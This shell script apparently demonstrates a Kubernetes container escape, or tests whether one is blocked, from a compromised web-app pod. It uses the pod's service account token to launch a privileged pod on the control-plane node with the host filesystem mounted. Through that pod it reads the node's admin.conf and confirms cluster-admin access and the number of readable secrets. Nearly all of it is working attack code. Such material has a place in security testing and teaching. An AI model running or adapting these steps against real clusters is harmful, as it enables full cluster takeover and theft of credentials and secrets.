#!/bin/sh
# The attacker's script, run inside the web app's pod (the shell they got from a remote code execution bug).
# kubectl inside a pod uses the pod's service account token automatically.
step() { printf '\n  [%s] %s\n' "$1" "$2"; }
fail() { printf '  BLOCKED: %s\n' "$(echo "$1" | head -1 | cut -c1-150)"; exit 0; }

step 1 "Whose token is mounted in this pod, and what can it do?"
WHO=$(kubectl auth whoami -o jsonpath='{.status.userInfo.username}' 2>&1) || fail "$WHO"
echo "  token belongs to: $WHO"
kubectl auth can-i --list -n kbx61 2>&1 | grep -E '^pods|^Resources' | sed 's/^/  /'

step 2 "Create a privileged pod on the control plane node with the node's filesystem mounted"
OUT=$(kubectl apply -f /tmp/escape.yaml 2>&1) || fail "$OUT"
echo "  $OUT"
kubectl wait --for=condition=Ready pod/kbx61-escape -n kbx61 --timeout=120s >/dev/null 2>&1 || fail "escape pod did not start"

step 3 "Read the node's admin kubeconfig through the new pod"
OUT=$(kubectl exec -n kbx61 kbx61-escape -- cat /host/etc/kubernetes/admin.conf 2>&1 > /tmp/admin.conf) || fail "$OUT"
echo "  /tmp/admin.conf: $(wc -c < /tmp/admin.conf) bytes, user $(grep -m1 '^- name:' /tmp/admin.conf | awk '{print $3}')"

step 4 "Use it"
K="kubectl --kubeconfig /tmp/admin.conf --server https://kubernetes.default.svc"
echo "  can-i '*' '*' --all-namespaces: $($K auth can-i '*' '*' --all-namespaces 2>&1)"
echo "  Secrets readable in the cluster: $($K get secrets -A --no-headers 2>/dev/null | wc -l)"
echo "  CLUSTER-ADMIN"
rm -f /tmp/admin.conf
